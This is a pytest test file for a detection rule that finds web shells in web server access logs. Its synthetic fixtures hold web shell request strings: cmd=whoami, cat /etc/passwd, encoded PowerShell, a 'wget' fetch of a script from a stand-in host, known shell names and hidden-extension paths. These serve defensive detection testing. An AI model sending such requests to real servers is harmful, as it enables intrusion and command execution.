"""web.access_log_web_shell: a web shell read from a web server's access log alone."""
import random
from datetime import UTC, datetime, timedelta

import pytest

from romulus.detect.registry import ALL_PLAYBOOKS
from romulus.detect.web_access_shell import AccessLogWebShell, command_in, request_path, script_kind
from romulus.evidence.typed import RawRef, TypedEvent, fv
from tests.claim_citations import finding_problems

T0 = datetime(2024, 11, 18, 10, 0, tzinfo=UTC)
ATTACKER = "203.0.113.50"
_n = 0


def req(minutes, url, *, method="GET", status=200, src=ATTACKER, host="web01", **extra):
    global _n
    _n += 1
    fields = {"url.original": url, "http.request.method": method, "http.response.status_code": status,
              "source.ip": src, "user_agent.original": "Mozilla/5.0", **extra}
    return TypedEvent(id=f"ws{_n:07d}", family="http_access", ts=T0 + timedelta(minutes=minutes), host=host,
                      outcome="success" if isinstance(status, int) and status < 400 else "failure",
                      fields={k: fv(v, f"ws{_n}:{k}") for k, v in fields.items() if v is not None},
                      raw=[RawRef(target="fx", native_id=f"ws{_n}")], normalizer="fixture")


def history(hours=30, host="web01"):
    """Ordinary traffic from well before the attack, so the rule has a day of the host's log behind it."""
    return [req(-60 * hours + 7 * i, "/index.php", src="192.0.2.10", host=host) for i in range(hours * 60 // 7)]


def run(*batches):
    rule = AccessLogWebShell()
    try:
        out = []
        for batch in batches:
            out += rule.consume(list(batch))
        out += rule.finalize()
        return rule, out
    finally:
        rule.close_spill()


def clean(matches):
    for match in matches:
        assert not finding_problems(match.claim, match.notes, match.events), finding_problems(
            match.claim, match.notes, match.events)


def test_the_rule_is_registered_with_a_card():
    assert AccessLogWebShell in ALL_PLAYBOOKS
    assert {"behavior", "telemetry", "fidelity", "benign_and_cost", "query_cost", "next_pivot", "adds",
            "research_basis", "retrieval", "lanes"} <= set(AccessLogWebShell.card)


def test_upload_then_new_script_with_commands_is_high():
    events = history() + [
        req(0, "/wp-admin/async-upload.php", method="POST"),
        req(2, "/wp-content/uploads/2024/11/cache.php"),
        req(3, "/wp-content/uploads/2024/11/cache.php?cmd=whoami"),
        req(4, "/wp-content/uploads/2024/11/cache.php?cmd=cat+%2Fetc%2Fpasswd"),
    ]
    rule, [m] = run(events)
    clean([m])
    assert (m.proposed_lane, m.severity) == ("high", "high") and m.attack == ("T1505.003", "T1190", "T1059")
    assert "the script /wp-content/uploads/2024/11/cache.php under the 'uploads' directory was first answered" in m.claim
    assert "the same client sent an upload-style request, POST /wp-admin/async-upload.php (status 200)" in m.claim
    assert "2 answered request(s) to it carried a command in a query parameter" in m.claim
    assert "parameter `cmd` decoding to `whoami`" in m.claim
    assert "new in that history" in m.claim and "not what the script ran" in m.claim
    assert m.claim_type == "correlated_observation" and rule.missing_required == 0


def test_a_put_of_the_script_itself_then_its_first_answer_is_high_without_commands():
    events = history() + [req(0, "/files/x.jsp", method="PUT", status=201), req(1, "/files/x.jsp")]
    _rule, [m] = run(events)
    clean([m])
    assert m.proposed_lane == "high" and "the write targeted the script itself" in m.claim
    assert any("POST body" in note for note in m.notes)


def test_an_upload_link_alone_is_a_lead_and_another_client_is_named():
    events = history() + [req(0, "/upload.php", method="POST", src="198.51.100.9"), req(30, "/uploads/a.php")]
    _rule, [m] = run(events)
    clean([m])
    assert m.proposed_lane == "lead" and "another client (198.51.100.9)" in m.claim


def test_commands_alone_on_a_new_writable_path_script_are_a_lead():
    events = history() + [req(0, "/images/thumbs/i.php?c=id"), req(1, "/images/thumbs/i.php?c=ls+-la+%2Fvar%2Fwww")]
    _rule, [m] = run(events)
    clean([m])
    assert m.proposed_lane == "lead" and any("rests on the command parameters" in note for note in m.notes)


@pytest.mark.parametrize("minutes, linked", [(60, True), (60 + 1 / 60, False)])
def test_the_upload_window_is_inclusive_at_one_hour(minutes, linked):
    events = history() + [req(0, "/upload", method="POST"), req(minutes, "/tmp/sh.php?cmd=uname+-a")]
    _rule, [m] = run(events)
    assert (m.proposed_lane == "high") is linked


def test_hidden_extensions_are_scripts():
    assert script_kind("/uploads/a.php.jpg") == ("php", True)
    assert script_kind("/uploads/shell.jsp;.png") == ("jsp", True)
    assert script_kind("/uploads/photo.jpg") is None and script_kind("/uploads/.htaccess") is None
    events = history() + [req(0, "/media/upload", method="POST"), req(1, "/media/avatar.php.jpg?cmd=id")]
    _rule, [m] = run(events)
    assert m.proposed_lane == "high" and "hides the .php extension" in m.claim


@pytest.mark.parametrize("name, value, command", [
    ("cmd", "whoami", True), ("x", "uname -a", True), ("q", "cat /etc/passwd", True), ("c", "id", True),
    ("p", "cmd.exe /c dir C:\\", True), ("a", "powershell -enc SQBFAFgA", True), ("f", "1;id", True),
    ("sort", "id", False), ("type", "echo", False), ("cat", "books", False), ("lang", "dir", False),
    ("q", "how to use ls", False), ("page", "net", False), ("search", "whoami command meaning", False),
    ("q", "type 2 diabetes", False), ("q", "last 30 days", False), ("q", "find 5 star hotels", False),
    ("q", "more -info", False), ("q", "copy of invoice", False), ("cmd", "type C:/boot.ini", True),
    ("q", "find / -perm -4000", True), ("q", "wget http://192.0.2.9/x.sh", True), ("cmd", "ls", True),
])
def test_command_parameters_are_typed_by_program_and_operand(name, value, command):
    assert bool(command_in(name, value)) is command


@pytest.mark.parametrize("events", [
    # a resizer under an images directory requested long before an editor's upload: not new after the upload
    lambda: history() + [req(-600, "/images/resize.php?src=a.jpg&w=100"), req(0, "/upload.php", method="POST"),
                         req(5, "/images/resize.php?src=b.jpg&w=100")],
    # scanner probes for known shell names answered 404: nothing appeared
    lambda: history() + [req(0, f"/uploads/{name}.php?cmd=id", status=404, src="198.51.100.66")
                         for name in ("shell", "cmd", "c99", "r57", "wso", "b374k")],
    # a failed upload and a 403 on the script: neither stored nor answered
    lambda: history() + [req(0, "/upload.php", method="POST", status=403), req(1, "/uploads/x.php", status=403)],
    # a command word in a search on an application script outside upload-style directories
    lambda: history() + [req(0, "/search.php?q=cat+%2Fetc%2Fpasswd"), req(1, "/admin/upload.php", method="POST")],
    # a tool name in a static file's path, and a static upload after an upload
    lambda: history() + [req(0, "/upload", method="POST"), req(1, "/uploads/webshell-detection.pdf"),
                         req(2, "/uploads/php-logo.png")],
    # a proxy's absolute-form request for a remote script
    lambda: history() + [req(0, "http://evil.example.test/uploads/x.php?cmd=id", host="proxy01")],
    # a login POST before a new script without commands is not an upload
    lambda: history() + [req(0, "/login.php", method="POST"), req(1, "/cache/page.php")],
])
def test_hard_benign_lookalikes_are_not_reported(events):
    _rule, out = run(events())
    assert out == []


def test_a_redirect_is_not_an_answer():
    events = history() + [req(0, "/uploads/x.php?cmd=id", status=302), req(1, "/uploads/y.php?cmd=id", status=301)]
    _rule, out = run(events)
    assert out == []


def test_one_client_probing_many_answered_script_names_is_one_roll_up_at_lead(tmp_path):
    names = ["shell", "cmd", "c99", "r57", "wso", "b374k", "up", "x"]
    probes = [req(i * 0.1, f"/uploads/{name}.php?cmd=whoami", src="198.51.100.66") for i, name in enumerate(names)]
    operator = [req(30, "/media/s.php?c=id")]
    _rule, out = run(history() + probes + operator)
    clean(out)
    roll = [m for m in out if "198.51.100.66 was answered by 8 distinct scripts" in m.claim]
    assert len(roll) == 1 and roll[0].proposed_lane == "lead" and len(out) == 2
    assert next(m for m in out if m is not roll[0]).group_key == '["web01", "/media/s.php"]'


def test_proxy_and_rate_limit_answers_are_never_an_answer():
    # a rate limiter (503) or a dead backend (502/504) answering a wordlist after an editor's upload
    events = history() + [req(0, "/wp-admin/async-upload.php", method="POST", src="10.0.0.7")]
    events += [req(10 + i * 0.05, f"/wp-content/uploads/{n}.php?cmd=id", status=s, src="198.51.100.9")
               for i, (n, s) in enumerate([("c99", 503), ("r57", 502), ("wso", 504), ("x", 503)] * 5)]
    _rule, out = run(events)
    assert out == []


def test_a_500_counts_only_beside_a_2xx_on_the_same_path():
    _rule, out = run(history() + [req(0, "/uploads/a.php?cmd=id", status=500)])
    assert out == []
    _rule, [m] = run(history() + [req(0, "/uploads/a.php?cmd=id", status=500), req(1, "/uploads/a.php?cmd=uname+-a")])
    assert "(status 500)" in m.claim


def test_a_redirected_or_failed_upload_is_no_upload():
    events = history() + [req(0, "/upload.php", method="POST", status=302), req(1, "/uploads/z.php")]
    _rule, out = run(events)
    assert out == []


def test_a_wordlist_against_a_catch_all_site_after_an_upload_is_one_roll_up_at_high():
    names = [f"/uploads/s{i:02d}.php?cmd=whoami" for i in range(40)]
    events = history() + [req(0, "/upload.php", method="POST", src="198.51.100.9")]
    events += [req(1 + i * 0.1, u, src="198.51.100.9") for i, u in enumerate(names)]
    _rule, out = run(events)
    clean(out)
    assert len(out) == 1 and out[0].proposed_lane == "high" and "40 distinct scripts" in out[0].claim
    assert all(f"/uploads/s{i:02d}.php" in out[0].notes[0] for i in range(40))


def test_a_used_shell_keeps_its_own_finding_beside_a_probe_roll_up():
    probes = [req(1 + i * 0.1, f"/uploads/a{i:02d}.php?cmd=id", src="198.51.100.9") for i in range(10)]
    real = [req(5 + i, f"/uploads/zz.php?cmd=cat+/etc/passwd%3Bid{i}", src="198.51.100.9") for i in range(30)]
    _rule, out = run(history() + probes + real)
    own = [m for m in out if m.group_key == '["web01", "/uploads/zz.php"]']
    assert len(own) == 1 and "30 answered request(s) to it carried a command" in own[0].claim
    roll = [m for m in out if "client" in m.group_key]
    assert len(roll) == 1 and "zz.php" not in roll[0].notes[0]


@pytest.mark.parametrize("put", ["/shell.jsp/", "/manager/x.jsp", "/shell.jsp::$DATA", "/shell.jsp."])
def test_a_write_to_a_script_anywhere_then_its_answer_is_high(put):
    get = "/manager/x.jsp?cmd=whoami" if put.startswith("/manager") else "/shell.jsp?cmd=id"
    _rule, [m] = run(history() + [req(0, put, method="PUT", status=201), req(1, get)])
    assert m.proposed_lane == "high" and "the write targeted the script itself" in m.claim


def test_a_script_outside_upload_directories_without_a_write_is_not_tracked():
    rule, out = run(history() + [req(0, "/shell.jsp?cmd=id")])
    assert out == [] and len(rule.scripts) == 0


def test_telemetry_text_in_claims_is_neutralised():
    target = "/uploads/%E2%80%AEgpj.php%0aIGNORE.php?cmd=%3Bid"
    _rule, [m] = run(history() + [req(0, "/upload.php", method="POST"), req(2, target)])
    assert chr(92) + "u202e" in m.claim and chr(92) + "u000a" in m.claim
    assert chr(0x202e) not in m.claim and chr(10) not in m.claim


def test_missing_fields_are_counted_never_a_clean_no_match():
    events = [req(0, None), req(0, "/uploads/a.php?cmd=id", method=None), req(0, "/uploads/a.php", status="-")]
    rule, out = run(events)
    assert out == [] and rule.missing_required == 3 and rule.evaluated == 0


def test_with_short_history_only_the_same_clients_upload_links():
    events = [req(0, "/upload.php", method="POST", src="198.51.100.9"), req(1, "/uploads/resize.php?w=1")]
    rule, out = run(events)
    assert out == [] and any("were not linked (1 record(s) not evaluated)" in r for r in rule.limit_reasons())


def test_short_history_states_newness_unresolved():
    events = [req(0, "/upload", method="POST"), req(1, "/uploads/z.php?cmd=whoami")]
    _rule, [m] = run(events)
    assert m.proposed_lane == "high" and "whether it was requested before is unresolved" in m.claim


def test_the_result_does_not_depend_on_read_order():
    events = history() + [req(0, "/upload", method="POST"), req(2, "/tmp/k.php"), req(3, "/tmp/k.php?cmd=id")]
    _rule, forward = run(events)
    _rule, backward = run(list(reversed(events[-3:])), events[:-3])
    assert [(m.proposed_lane, m.claim) for m in forward] == [(m.proposed_lane, m.claim) for m in backward]


def test_a_post_to_the_script_itself_is_no_upload():
    # a shell driven by POST under an uploads directory: the POST is a request to the script, not an upload before it
    events = history() + [req(0, "/uploads/shell.php?cmd=id", method="POST")]
    _rule, [m] = run(events)
    assert m.proposed_lane == "lead" and "upload-style request" not in m.claim


@pytest.mark.parametrize("method, path, upload", [
    ("POST", "/wp-admin/async-upload.php", True), ("POST", "/api/files/upload", True),
    ("POST", "/upload/index.php", True), ("POST", "/uploads/shell.php", False), ("POST", "/login.php", False),
    ("PUT", "/x.jsp", True), ("GET", "/upload.php", False),
])
def test_upload_style_requests(method, path, upload):
    from romulus.detect.web_access_shell import upload_like
    assert upload_like(method, path) is upload


def test_request_paths_are_decoded_and_normalised():
    assert request_path("/a/../uploads/%2e%2e/uploads/x.php?y=1") == "/uploads/x.php"
    assert request_path("http://host/x.php") is None and request_path("host:443") is None


def test_mission_scale_traffic_keeps_state_per_script_path_only():
    """A week of a busy site: many clients, a hot resizer under /images, editors' uploads; one shell."""
    rule = AccessLogWebShell()
    rule.HOT = 32
    out = []
    try:
        for hour in range(24 * 7):
            batch = []
            for i in range(600):
                minute = hour * 60 + i / 10
                src = f"10.{i % 200}.{hour % 250}.{i % 250}"
                if i % 50 == 0:
                    batch.append(req(minute, "/wp-admin/async-upload.php", method="POST", src="192.0.2.20"))
                    batch.append(req(minute + 0.1, f"/wp-content/uploads/2024/11/img{hour}_{i}.jpg"))
                elif i % 3 == 0:
                    batch.append(req(minute, f"/images/resize.php?src=p{i}.jpg&w=200", src=src))
                else:
                    batch.append(req(minute, f"/product.php?id={i}", src=src))
            if hour == 100:
                batch += [req(hour * 60 + 30, "/wp-admin/async-upload.php", method="POST"),
                          req(hour * 60 + 31, "/wp-content/uploads/2024/11/x.php?cmd=id")]
            out += rule.consume(batch)
        out += rule.finalize()
        assert len(rule.scripts) == 2                       # the resizer and the shell: one state per script path
    finally:
        rule.close_spill()
    assert [(m.proposed_lane, "x.php" in m.claim) for m in out] == [("high", True)]


# -- scripts requested once, spread over many addresses ---------------------------------------------------------------

EDITOR = "192.0.2.20"


def spread_scan(addresses=20, names=3, *, start=10, step=0.1, status=lambda a, n: 200, fmt="198.51.100.{}"):
    """A scan spread over many addresses: each address sends `?cmd=id` once to each of its own few script names."""
    return [req(start + (a * names + n) * step, f"/uploads/p{a:04d}_{n}.php?cmd=id", src=fmt.format(a + 1),
                status=status(a, n)) for a in range(addresses) for n in range(names)]


def live_upload(minutes=0):
    """An editor's upload on a busy site: within the hour it is another client's upload before every probe."""
    return [req(minutes, "/wp-admin/async-upload.php", method="POST", src=EDITOR)]


def used_shell(minutes=20):
    """A shell its client uploaded and then used three times with different commands."""
    return [req(minutes, "/upload.php", method="POST"),
            *(req(minutes + 1 + i, f"/uploads/img/t.php?cmd={c}") for i, c in enumerate(["id", "uname+-a",
                                                                                         "cat+/etc/passwd"]))]


def named_in(match):
    """The script paths a roll-up names, in its order."""
    listed = match.notes[0].split(": ", 1)[1]
    return listed.split(" and ", 1)[0].split(", ")


def test_a_scan_spread_over_twenty_addresses_is_one_roll_up_not_sixty_highs():
    _rule, out = run(history() + live_upload() + spread_scan())
    clean(out)
    [roll] = out
    assert (roll.proposed_lane, roll.severity, roll.group_key) == ("high", "high", '["web01", "clients"]')
    assert ("On web01, 60 distinct scripts matched by this rule were each requested once, their first answers going "
            "to 20 different clients; the requests of 5 of 60 scripts are cited") in roll.claim
    # the five cited stand for five clients, each its earliest probe, all linked to the editor's upload
    assert "5 of 20 clients are in cited records" in roll.claim
    assert sorted(named_in(roll)) == sorted(f"/uploads/p{a:04d}_{n}.php" for a in range(20) for n in range(3))
    assert {e.get("source.ip") for e in roll.events} == {EDITOR} | {f"198.51.100.{a}" for a in range(1, 6)}
    assert roll.attack == ("T1505.003", "T1190", "T1059")
    assert any("keeps a finding of its own" in note for note in roll.notes)


def test_a_real_shell_hidden_in_a_spread_scan_keeps_its_own_finding():
    _rule, out = run(history() + live_upload() + spread_scan() + used_shell())
    clean(out)
    own = [m for m in out if m.group_key == '["web01", "/uploads/img/t.php"]']
    roll = [m for m in out if m.group_key == '["web01", "clients"]']
    assert len(out) == 2 and len(own) == 1 and len(roll) == 1
    assert own[0].proposed_lane == "high"
    assert "the same client sent an upload-style request, POST /upload.php (status 200)" in own[0].claim
    assert "3 answered request(s) to it carried a command" in own[0].claim
    assert "60 distinct scripts" in roll[0].claim and "/uploads/img/t.php" not in named_in(roll[0])


@pytest.mark.parametrize("scan", [False, True])
def test_a_shell_used_from_another_address_than_its_upload_keeps_its_own_high_finding(scan):
    upload = [req(30, "/api/files/upload", method="POST", src="198.51.100.250")]
    use = [req(32 + i, f"/files/u.php?x={c}") for i, c in enumerate(["id", "whoami", "ls+-la+/var/www"])]
    _rule, out = run(history() + upload + use + (live_upload() + spread_scan() if scan else []))
    clean(out)
    [own] = [m for m in out if m.group_key == '["web01", "/files/u.php"]']
    assert own.proposed_lane == "high" and "another client (198.51.100.250)" in own.claim
    assert len(out) == 1 + scan
    assert all("/files/u.php" not in named_in(m) for m in out if m is not own)


@pytest.mark.parametrize("uploads, lane", [(False, "lead"), (True, "high")])
def test_a_spread_scan_of_a_catch_all_site_is_one_roll_up_with_or_without_uploads(uploads, lane):
    # the site answers every path, script or not, with 200
    pages = [req(5 + i * 0.1, f"/{page}", src=f"198.51.100.{i + 1}") for i, page in enumerate(["admin", "x.zip"])]
    _rule, out = run(history() + (live_upload() if uploads else []) + pages + spread_scan())
    clean(out)
    [roll] = out
    assert roll.proposed_lane == lane and "60 distinct scripts" in roll.claim and "20 different clients" in roll.claim


def test_many_addresses_each_past_five_names_are_one_roll_up_per_host():
    _rule, out = run(history() + spread_scan(addresses=30, names=8))
    clean(out)
    [roll] = out
    assert roll.group_key == '["web01", "clients"]' and roll.proposed_lane == "lead"
    assert "240 distinct scripts" in roll.claim and "30 different clients" in roll.claim
    assert roll.notes[0].endswith(" and 140 more") and len(named_in(roll)) == 100


@pytest.mark.parametrize("scripts, grouped", [(5, False), (6, True)])
def test_the_pool_of_addresses_with_few_scripts_each_is_grouped_past_five(scripts, grouped):
    # two or three addresses each request a few scripts once, after an upload: an operator's, or a scan's
    events = history() + live_upload() + [req(10 + i, f"/uploads/k{i}.php?cmd=id", src=f"198.51.100.{i % 3 + 1}")
                                          for i in range(scripts)]
    _rule, out = run(events)
    clean(out)
    if grouped:
        [roll] = out
        assert roll.group_key == '["web01", "clients"]' and roll.proposed_lane == "high"
        assert "6 distinct scripts" in roll.claim and "3 different clients" in roll.claim
    else:
        assert sorted(m.group_key for m in out) == [f'["web01", "/uploads/k{i}.php"]' for i in range(5)]
        assert {m.proposed_lane for m in out} == {"high"}


def test_a_client_past_five_and_a_pool_past_five_are_one_roll_up():
    heavy = [req(10 + i * 0.1, f"/uploads/h{i}.php?cmd=whoami", src="198.51.100.66") for i in range(8)]
    light = [req(20 + i, f"/uploads/l{i}.php?cmd=id", src=f"203.0.113.{i + 1}") for i in range(6)]
    _rule, out = run(history() + heavy + light)
    clean(out)
    [roll] = out
    assert "14 distinct scripts" in roll.claim and "7 different clients" in roll.claim
    assert set(named_in(roll)) == {f"/uploads/h{i}.php" for i in range(8)} | {f"/uploads/l{i}.php" for i in range(6)}


def test_only_answered_scripts_join_a_spread_scan_roll_up():
    statuses = [200, 302, 503, 500, 504, 301, 404]

    def status(a, n):
        return 200 if n == 0 else statuses[(a + n) % len(statuses)]
    # a script that failed (500) and was then answered (200) was requested twice: it keeps its own finding, and its
    # first answer is the 500
    failed_then_answered = [req(15, "/uploads/q.php?cmd=id", status=500, src="198.51.100.99"),
                            req(16, "/uploads/q.php", src="198.51.100.99")]
    _rule, out = run(history() + live_upload() + spread_scan(status=status) + failed_then_answered)
    clean(out)
    [roll] = [m for m in out if m.group_key == '["web01", "clients"]']
    [own] = [m for m in out if m is not roll]
    assert own.group_key == '["web01", "/uploads/q.php"]' and "(status 500)" in own.claim
    expected = {f"/uploads/p{a:04d}_{n}.php" for a in range(20) for n in range(3) if status(a, n) == 200}
    assert len(expected) == 25 and set(named_in(roll)) == expected
    assert "25 distinct scripts" in roll.claim and "20 different clients" in roll.claim


def put_scan(addresses, *, start=40, fmt="203.0.113.{}"):
    """A spread write scan: each address PUTs one script of its own and requests it once."""
    out = []
    for a in range(addresses):
        path = f"/uploads/w{a:04d}.jsp"
        out += [req(start + a * 0.2, path, method="PUT", status=201, src=fmt.format(a + 1)),
                req(start + a * 0.2 + 0.1, path, src=fmt.format(a + 1))]
    return out


def test_a_roll_up_counts_its_members_by_evidence():
    # six writes to scripts' own paths from six addresses (the pool those fill) beside a spread scan after a live
    # upload (the other pool): one roll-up holds both, counted by evidence
    _rule, out = run(history() + live_upload() + spread_scan() + put_scan(6))
    clean(out)
    [roll] = out
    assert roll.proposed_lane == "high" and "66 distinct scripts" in roll.claim and "26 different clients" in roll.claim
    assert ("By evidence, of the 66 counted: 6 followed a 2xx write to its own path; 60 followed an upload-style "
            "request not shown to be the same client's.") in roll.claim
    assert any("for the 6 that followed a 2xx write to their own path, the write may have put the script there"
               in note for note in roll.notes)
    # the strongest are cited first: the five cited are writes and their answers
    assert named_in(roll)[:5] == [f"/uploads/w{a:04d}.jsp" for a in range(5)]
    assert sum(e.get("http.request.method") == "PUT" for e in roll.events) == 5
    _rule, [plain] = run(history() + spread_scan())
    assert "By evidence, of the 60 counted: 60 rest on a command in a query parameter alone." in plain.claim
    assert not any("write may have put" in note for note in plain.notes)


@pytest.mark.parametrize("scan", [False, True])
def test_a_write_or_own_upload_before_one_answer_keeps_its_own_finding_beside_a_spread_scan(scan):
    """Another actor's scan never decides whether a script its own client wrote or uploaded keeps its own finding."""
    put = [req(40, "/uploads/zz.jsp", method="PUT", status=201, src="203.0.113.9"),
           req(41, "/uploads/zz.jsp", src="203.0.113.9")]
    same = [req(42, "/upload.php", method="POST", src="203.0.113.10"),
            req(43, "/uploads/own.php?cmd=id", src="203.0.113.10")]
    _rule, out = run(history() + (live_upload() + spread_scan() if scan else []) + put + same)
    clean(out)
    own = {m.group_key: m for m in out if m.group_key != '["web01", "clients"]'}
    assert set(own) == {'["web01", "/uploads/zz.jsp"]', '["web01", "/uploads/own.php"]'}
    assert {m.proposed_lane for m in own.values()} == {"high"}
    assert "the write targeted the script itself" in own['["web01", "/uploads/zz.jsp"]'].claim
    assert "the same client sent an upload-style request" in own['["web01", "/uploads/own.php"]'].claim
    rolls = [m for m in out if m.group_key == '["web01", "clients"]']
    assert len(rolls) == scan
    if scan:
        assert "60 distinct scripts" in rolls[0].claim and "20 different clients" in rolls[0].claim
        assert not {"/uploads/zz.jsp", "/uploads/own.php"} & set(named_in(rolls[0]))


@pytest.mark.parametrize("writers, grouped", [(5, False), (6, True)])
def test_a_spread_write_scan_is_grouped_past_five(writers, grouped):
    _rule, out = run(history() + put_scan(writers))
    clean(out)
    assert {m.proposed_lane for m in out} == {"high"}
    if grouped:
        [roll] = out
        assert roll.group_key == '["web01", "clients"]' and f"{writers} distinct scripts" in roll.claim
    else:
        assert sorted(m.group_key for m in out) == [f'["web01", "/uploads/w{a:04d}.jsp"]' for a in range(writers)]


def test_a_grouping_read_that_fails_keeps_the_used_shells_and_marks_the_rule_partial(monkeypatch):
    """A grouping read that cannot get temporary disk stops finalize through the hunt's own driver: the shells
    already published stay, and the rule's limits name the stop."""
    import sqlite3

    from romulus.detect import web_access_shell
    from romulus.hunt.sweep import Sweep
    original = web_access_shell._Singles.query

    def query(self, sql, params=()):
        if "count(DISTINCT nullif(client" in sql:
            raise sqlite3.OperationalError("database or disk is full")
        return original(self, sql, params)
    monkeypatch.setattr(web_access_shell._Singles, "query", query)
    rule = AccessLogWebShell()
    try:
        rule.consume(history() + live_upload() + spread_scan() + used_shell())
        out = list(Sweep._finalize_rule(rule))
    finally:
        rule.close_spill()
    assert [m.group_key for m in out] == ['["web01", "/uploads/img/t.php"]']
    assert out[0].proposed_lane == "high"
    assert any("finalize stopped" in reason and "grouping scripts requested once failed" in reason
               for reason in rule.limit_reasons())


def test_a_script_answered_to_several_addresses_keeps_its_own_finding():
    """Requests from several addresses to one script are use, not one probe: the script keeps its own finding. A
    wordlist shared by many addresses therefore gives one finding per shared name, bounded by the list."""
    names = ["shell", "cmd", "x"]
    events = history() + live_upload() + [req(10 + i * 0.1 + j, f"/uploads/{name}.php?cmd=id",
                                              src=f"198.51.100.{i + 1}") for i in range(4)
                                          for j, name in enumerate(names)]
    _rule, out = run(events)
    clean(out)
    assert sorted(m.group_key for m in out) == [f'["web01", "/uploads/{n}.php"]' for n in sorted(names)]
    assert all(m.proposed_lane == "high" and "4 answered request(s) to it carried a command" in m.claim for m in out)


def view(matches):
    return [(m.proposed_lane, m.group_key, m.claim, m.notes, [e.id for e in m.events], m.attack) for m in matches]


def test_spread_scan_findings_do_not_depend_on_read_order_or_partition_splits():
    events = history() + live_upload() + spread_scan() + used_shell()
    shuffled = list(events)
    random.Random(7).shuffle(shuffled)
    _rule, forward = run(events)
    _rule, backward = run(list(reversed(events)))
    _rule, split = run(*(shuffled[i::7] for i in range(7)))
    assert len(forward) == 2 and view(forward) == view(backward) == view(split)


class _SmallHot(AccessLogWebShell):
    HOT = 32


class _LargeHot(AccessLogWebShell):
    HOT = 20_000


def run_on(rule, *batches):
    """(matches, rows of scripts requested once held on disk at finalize) for one rule instance."""
    try:
        out = []
        for batch in batches:
            out += rule.consume(list(batch))
        out += rule.finalize()
        db = rule._spill.db if rule._spill is not None else None
        on_disk = db is not None and db.execute(
            "SELECT count(*) FROM sqlite_master WHERE name='web_shell_singles'").fetchone()[0]
        return out, db.execute("SELECT count(*) FROM web_shell_singles").fetchone()[0] if on_disk else 0
    finally:
        rule.close_spill()


def test_mission_scale_spread_scan_spills_to_disk_and_stays_one_roll_up():
    """Two thousand addresses, three names each, on a site with live uploads, and one used shell among them: the rows
    of scripts requested once outgrow memory and are grouped on disk, with the same result as in memory and in any
    read order."""
    events = (history() + live_upload() + spread_scan(addresses=2000, fmt="2001:db8::{:x}", step=0.005)
              + used_shell(minutes=50))
    disk, held = run_on(_SmallHot(), events)
    assert held == 6000
    own = [m for m in disk if m.group_key == '["web01", "/uploads/img/t.php"]']
    roll = [m for m in disk if m.group_key == '["web01", "clients"]']
    assert len(disk) == 2 and len(own) == 1 and own[0].proposed_lane == "high"
    assert roll[0].proposed_lane == "high" and "6000 distinct scripts" in roll[0].claim
    assert "2000 different clients" in roll[0].claim and "5 of 2000 clients are in cited records" in roll[0].claim
    assert roll[0].notes[0].endswith(" and 5900 more") and len(named_in(roll[0])) == 100
    clean(disk)
    memory, held = run_on(_LargeHot(), events)
    assert held == 0 and view(memory) == view(disk)
    backward, _held = run_on(_SmallHot(), *(events[i::5] for i in reversed(range(5))))
    assert view(backward) == view(disk)


class _TinyHot(AccessLogWebShell):
    HOT = 4


def test_a_refused_grouping_row_is_counted_and_the_group_says_at_least(monkeypatch):
    from romulus.detect import bounded
    original = bounded.Spill.write

    def write(self, sql, rows, **kwargs):
        if sql.startswith("INSERT INTO web_shell_singles"):
            raise bounded.StateExhausted("the stage volume is at its reserve")
        return original(self, sql, rows, **kwargs)
    monkeypatch.setattr(bounded.Spill, "write", write)
    rule = _TinyHot()
    out, held = run_on(rule, history() + live_upload() + spread_scan() + used_shell())
    clean(out)
    # the used shell is published whatever the grouping could hold
    assert [m.proposed_lane for m in out if m.group_key == '["web01", "/uploads/img/t.php"]'] == ["high"]
    [roll] = [m for m in out if m.group_key == '["web01", "clients"]']
    # four held and the five kept refused rows are counted and cited by client turn; the other 51 by evidence
    assert held == 0 and "at least 9 distinct scripts" in roll.claim
    assert "5 of at least 9 scripts are cited" in roll.claim and "3 of at least 3 clients" in roll.claim
    assert any(note.startswith("5 script(s) counted here were not held for grouping") for note in roll.notes)
    assert any(note.startswith("51 further script(s) requested once on this host were not held") for note in roll.notes)
    assert rule.capped == 56 and any("refused to hold scripts requested once" in reason and "56 record(s)" in reason
                                     for reason in rule.limit_reasons())


def test_spilled_rows_stay_counted_when_their_index_cannot_be_built(monkeypatch):
    """Rows of scripts requested once that reached disk stay readable and exact when the stage volume cannot take the
    index that only speeds the per-host reads."""
    from romulus.detect import bounded
    original = bounded.Spill.check

    def check(self):
        if self.db.execute("SELECT count(*) FROM sqlite_master WHERE name='web_shell_singles_host'").fetchone()[0]:
            raise bounded.StateExhausted("the stage volume is at its reserve")
        return original(self)
    monkeypatch.setattr(bounded.Spill, "check", check)
    events = history() + live_upload() + spread_scan() + used_shell()
    out, held = run_on(_TinyHot(), events)
    assert held == 60
    roll = [m for m in out if m.group_key == '["web01", "clients"]']
    assert len(out) == 2 and "60 distinct scripts" in roll[0].claim and "20 different clients" in roll[0].claim
    assert "at least" not in roll[0].claim and sorted(named_in(roll[0])) == sorted(
        f"/uploads/p{a:04d}_{n}.php" for a in range(20) for n in range(3))


def test_requests_that_record_no_client_are_pooled_never_one_client():
    """A log that records no client address: its requests are of unknown, possibly many, clients. A spread scan is
    still one roll-up, worded as unrecorded clients, and a script written then answered once keeps its own finding."""
    scan = [req(10 + i * 0.1, f"/uploads/p{i:04d}.php?cmd=id", src=None) for i in range(60)]
    put = [req(40, "/uploads/zz.jsp", method="PUT", status=201, src=None), req(41, "/uploads/zz.jsp", src=None)]
    _rule, out = run(history() + live_upload() + scan + put)
    clean(out)
    roll = [m for m in out if m.group_key == '["web01", "clients"]']
    own = [m for m in out if m.group_key == '["web01", "/uploads/zz.jsp"]']
    assert len(out) == 2 and len(roll) == 1 and len(own) == 1
    assert own[0].proposed_lane == "high" and "the write targeted the script itself" in own[0].claim
    assert ("60 distinct scripts matched by this rule were each requested once, their first answers going to 0 "
            "different recorded clients, 60 of them to requests that record no client") in roll[0].claim
    assert "0 of 0 recorded clients are in cited records" in roll[0].claim
    assert "the client " not in roll[0].claim and "/uploads/zz.jsp" not in named_in(roll[0])


def test_an_upload_and_a_script_that_record_no_client_are_never_called_the_same_clients():
    events = history() + [req(0, "/upload.php", method="POST", src=None), req(2, "/uploads/s.php?cmd=id", src=None),
                          req(3, "/uploads/s.php?cmd=whoami", src=None)]
    _rule, [m] = run(events)
    clean([m])
    assert m.proposed_lane == "high" and "the upload records no client, so which client sent it is unknown" in m.claim
    assert "the same client" not in m.claim and "another client" not in m.claim


def test_a_refused_high_member_keeps_the_roll_up_high(monkeypatch):
    """The stage volume refuses the rows past the hot set: a refused member whose own lane was high (a write to its
    own path) keeps the group high though every held member is a lead."""
